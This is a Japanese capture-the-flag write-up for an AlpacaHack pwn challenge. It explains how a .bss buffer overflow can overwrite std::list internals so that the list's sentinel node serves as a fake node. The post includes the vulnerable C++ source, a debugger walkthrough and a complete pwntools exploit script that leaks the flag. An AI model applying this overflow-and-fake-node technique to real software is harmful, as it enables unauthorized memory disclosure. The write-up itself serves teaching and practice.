---
title: 'Daily-AlpacaHack 「c++ pwn: list structure」Hard Writeup'
description: '.bss 上のBOFと，std::list の番兵ノードを偽ノードとして再利用する手法を組み合わせたPwn問題'
date: 2026-12-15 21:11:00 +0900
categories: [CyberSecurity, CTF]
tags: [alpacahack, pwn, cpp]
mermaid: true
---

# daily_alpaca-pwn-hard-cpp_pwn_list_structure

## Summary

本問は，C++17でコンパイルされたバイナリの `std::cin >> buf` による **`.bss` 上のBOF** と，**`std::list` の番兵ノードを偽ノードとして再利用する** 手法を組み合わせたPwn問題です．  
グローバル変数 `buf[0x10]` の直後に `std::list<char *> l` の本体 (`_M_next` / `_M_prev` / `_M_size`) が配置されているため，BoFで `_M_size` を `flag[]` のアドレスに書き換えます．  
なお，`_M_next` は空リストのため元から `l` 自身のアドレスを指していますが，`_M_size` まで連続して書き込む必要があるため，同じ値で上書きして保ちます．  
すると `*l.begin()` は「`_M_next` が指すノードの `+0x10` (`_M_storage`)」= `l._M_size` を `char *` として読み出し，`std::cout << *l.begin()` の評価でそれが文字列の先頭アドレスとして扱われる (任意アドレス読み出し) ため，事前に `fgets()` で読み込まれたフラグが出力されます．  
[`std::vector` 版]({% post_url ctfs/daily_alpaca_hack/2026-12-15-cpp_pwn_struct_vector %}) と異なり，ポインタを直接差し替えるのではなく **1段の間接参照 (`ノード + 0x10`) を偽装する** 必要があります．

> - **Category**: Pwn
> - **Description**: cppの世界3! 今回はlistパカ!
> - **Tools & TechStack**:
> 	- Cpp
> 	- Pwntools
> 	- Pwndbg
> - **Release**: 2026/12/12
{: .prompt-info }

**配布ファイル**
```
.
├── chal
├── chal.cpp
├── compose.yml
├── Dockerfile
└── flag.txt

1 directory, 5 files
```

**バイナリ防御機構**
```shell
$ file ./chal
./chal: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=2a4446e56db649ff59a20810cfe8816ebe3ace59, for GNU/Linux 3.2.0, not stripped

$ checksec --file=chal        
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

---
## ソースコードを読む

`chal.cpp`
```cpp
// g++ chal.cpp -o chal -no-pie -std=c++17
#include <cstdio>
#include <cstdlib>
#include <vector>
#include <iostream>
#include <list>

char buf[0x10];
std::list<char *> l;
char flag[0x40];

int main(void) {
    FILE *f = fopen("flag.txt", "r");
    if (!f || !fgets(flag, sizeof(flag), f)) {
        std::cout << "open flag.txt failed. please open a ticket";
        exit(1);
    }

    std::cin >> buf;
    std::cout << *l.begin() << '\n';
}

__attribute__((constructor))
void setup() {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
}
```

19行目で標準入力から `buf[0x10]` に `std::cin` で直接値を読み込んでいるため，`buf[0x10]` にBoF脆弱性があります．

## **libstdc++** の実装を読む

### 1. `std::list` オブジェクトのレイアウト (`_List_node_base`)

`stl_list.h`
```cpp
//...
struct _List_node_base
{
	_List_node_base* _M_next;
	_List_node_base* _M_prev;
}

//...

// iterators
/**
*  Returns a read/write iterator that points to the first element in the
*  %list.  Iteration is done in ordinary element order.
*/
_GLIBCXX_NODISCARD
iterator
begin() _GLIBCXX_NOEXCEPT
{ return iterator(this->_M_impl._M_node._M_next); }
```

| オフセット   | 内容                       | サイズ |
| ------- | ------------------------ | --- |
| `+0x00` | `_M_next` (先頭ノードへのポインタ)  | 8   |
| `+0x08` | `_M_prev` (最後尾ノードへのポインタ) | 8   |
| `+0x10` | `_M_size` (要素数)          | 8   |

**libstdc++**[^1] の実装を読むと，`std::list` オブジェクト自体には3つのメンバ変数を保持していることが分かります．(24B)
`begin()` は `this->_M_impl._M_node._M_next` からイテレータを作って返しています．
また，リストが空のため，デフォルトコンストラクタが `_M_next = _M_prev = this`，`_M_size = 0` に初期化します．
`l` はグローバルオブジェクトなので，このコンストラクタは `main` より前に実行されます．

**`std:list` オブジェクト**
```shell
pwndbg> b *main+215
Breakpoint 1 at 0x40132d

pwndbg> r

pwndbg> telescope 0x404310 3
00:0000│     0x404310 (l[abi:cxx11]) ◂— 0x404310 (l[abi:cxx11])
01:0008│     0x404318 (l[abi:cxx11]+8) —▸ 0x404310 (l[abi:cxx11]) ◂— 0x404310 (l[abi:cxx11])
02:0010│ rdi 0x404320 (l[abi:cxx11]+16) ◂— 0

pwndbg> x/3gx 0x404310
0x404310 <_Z1lB5cxx11>: 0x0000000000404310      0x0000000000404310
0x404320 <_Z1lB5cxx11+16>:      0x0000000000000000
```

適当な位置にbpを張って，確認すると (`_M_next (0x404310...0x404318)` / `_M_prev (0x404318...0x404320)`) に自分自身のアドレス (`0x404310`) が入っていることが確認できました．

### 2. `_List_node<char *>` ノード実体のレイアウト

`std::list` オブジェクトのポインタが指すノード実体のレイアウトは，以下になっています．

| **オフセット**   | **メンバ・領域**   | **型・役割**                                 | **サイズ** |
| ----------- | ------------ | ---------------------------------------- | ------- |
| **`+0x00`** | `_M_next`    | `_List_node_base*` (次ノードへのポインタ)          | 8バイト    |
| **`+0x08`** | `_M_prev`    | `_List_node_base*` (前ノードへのポインタ)          | 8バイト    |
| **`+0x10`** | `_M_storage` | `char*` 用のアライン済みバッファ (`_M_valptr()` で参照) | 8バイト    |

`chal.cpp` で `*l.begin()` を呼び出しているため，これは以下の動作になります．

- `l.begin()`: 先頭要素ノードを指すポインタを持つ `std::list<char *>::iterator` を返す．
リストが空の場合は、番兵ノード（`&l._M_node`）を指すイテレータになる
- `*l.begin()`: イテレータの指す先頭ノードにアクセスし，そのノード内に保持されている **`char *` (文字列の先頭アドレス) への参照** を返す
  - 実際には，`_M_next` から `+0x10` 進んだ `_M_storage` への参照 (`char *&`) が返り，`cout` がその位置に格納された値を文字列の先頭アドレスとして読む
- `std::cout << *l.begin()`: `char *` を `operator<<` に渡すと，C++の `std::ostream` はそれを **文字列の開始アドレス** として扱い，`'\0'` が出るまで文字を出力する

## エクスプロイトの作成・実行

### ペイロードに必要なアドレスを求める

```shell
pwndbg> p &buf
$1 = (<data variable, no debug info> *) 0x404300 <buf>

pwndbg> p &l
$2 = (<data variable, no debug info> *) 0x404310 <l[abi:cxx11]>

pwndbg> p &flag
$3 = (<data variable, no debug info> *) 0x404340 <flag>

pwndbg> p (char *)&l - (char *)&buf
$5 = 0x10
```

- **`buf[]` から `l` までのオフセット:** `l - buf = 0x404310 - 0x404300 = 0x10 = 16`
	- **`buf[]` の先頭アドレス:** `0x404300`
	- **`l` の先頭アドレス:** `0x404310`
- **`flag[]` の先頭アドレス:** `0x404340`

### ペイロード構築

必要なのは，次の条件を満たす偽ノードです．

- 偽ノードの先頭アドレスを `_M_next` に入れる
- そのノードの `+0x10` に，`flag` を指す値 (`0x404340`) があること

偽ノードにするための領域は，BoFでの任意書き込みが可能な範囲に存在する必要があります．
以下で，条件を満たす以下のペイロードが作れます．

1. `buf` から連続して書き込み，`l._M_next` を元の値 (`l` 自身のアドレス `0x404310`) で上書きして保つ．
   空リストなので `_M_next` は元から `0x404310` だが，`_M_size` まで届くには `_M_next`，`_M_prev` を通過して書く必要がある (`_M_prev` は使われないので任意の値で埋める)
2. `flag` のアドレス (`0x404340`) で `l._M_size` (ノードアドレス `0x404310` + `0x10` = `0x404320`，偽ノードの `_M_storage`) を上書きする
3. `begin()` が，`l._M_next` を読み，ノードアドレスを取得する
4. `*l.begin()` が，ノードアドレス (`0x404310`) + `0x10` = `0x404320` (`l._M_size`，偽ノードの `_M_storage`) の値を読み，`flag` 文字列ポインタ (`char *`) を取得する
5. `cout <<` が `char *` を読み，flag文字列本体を標準出力に出す

**図1: ペイロードがどこに書き込まれるか**
```mermaid
flowchart LR
    subgraph PAYLOAD["payload (sendline)"]
        direction TB
        A["b'a' × 16<br/>(offset 0x00–0x0f)"]
        B["p64(0x404310)<br/>(offset 0x10-0x17)"]
        C["b'b' × 8<br/>(offset 0x18–0x1f)"]
        D["p64(0x404340)<br/>(offset 0x20–0x27)"]
    end

    subgraph BSS[".bss (書き込み後)"]
        direction TB
        BUF["0x404300 buf[0x10]<br/>'aaaaaaaaaaaaaaaa'"]
        NEXT["0x404310 l._M_next<br/>= 0x404310 (自分自身)"]
        PREV["0x404318 l._M_prev<br/>= 'bbbbbbbb'"]
        SIZE["0x404320 l._M_size<br/>= 0x404340"]
    end

    A --> BUF
    B --> NEXT
    C --> PREV
    D --> SIZE
```

### エクスプロイトの実装

**図2: `std::cout << *l.begin()` がたどる順番**
```mermaid
%%{init: {
  "themeVariables": {"fontSize": "16px"},
  "flowchart": {"diagramPadding": 24, "padding": 10, "nodeSpacing": 30, "rankSpacing": 50}
}}%%
flowchart TD
NEXT["l._M_next<br>(0x404310)"] -->|"1: begin()<br>_M_next を読む"| NODE["偽ノード = l 自身<br>0x404310"]
NODE -->|"2: it<br>0x404310 + 0x10 を読む"| SIZE["0x404320 (_M_size)<br>値 = 0x404340"]
SIZE -->|"3: cout が char* として<br>指す先を読む"| FLAG["0x404340 flag<br>'flag{...}' を出力"]
```

```python
from pwn import *

elf = ELF("chal", checksec=False)

p = remote("localhost", 1337)

OFFSET1 = 16
OFFSET2 = 8

flag_addr = elf.sym.get("flag", 0x404340)
list_addr = elf.sym.get("_Z1lB5cxx11", 0x404310) # `l` はABIタグ付きでマングル

log.info(f"flag_addr: {hex(flag_addr)}")
log.info(f"list_addr: {hex(list_addr)}")

payload = b"a" * OFFSET1 + p64(list_addr) + b"b" * OFFSET2 + p64(flag_addr)
p.sendline(payload)

line = p.recvline(timeout=3)
print(line.decode(errors="replace"))
```

**エクスプロイト実行結果**
```shell
$ python3 chal.py
[*] flag_addr: 0x404340
[*] list_addr: 0x404310
Alpaca{REDACTED}
```

---

## References

[^1]: [libstdc++: stl\_list.h Source File](https://gcc.gnu.org/onlinedocs/gcc-12.2.0/libstdc++/api/a00680_source.html)
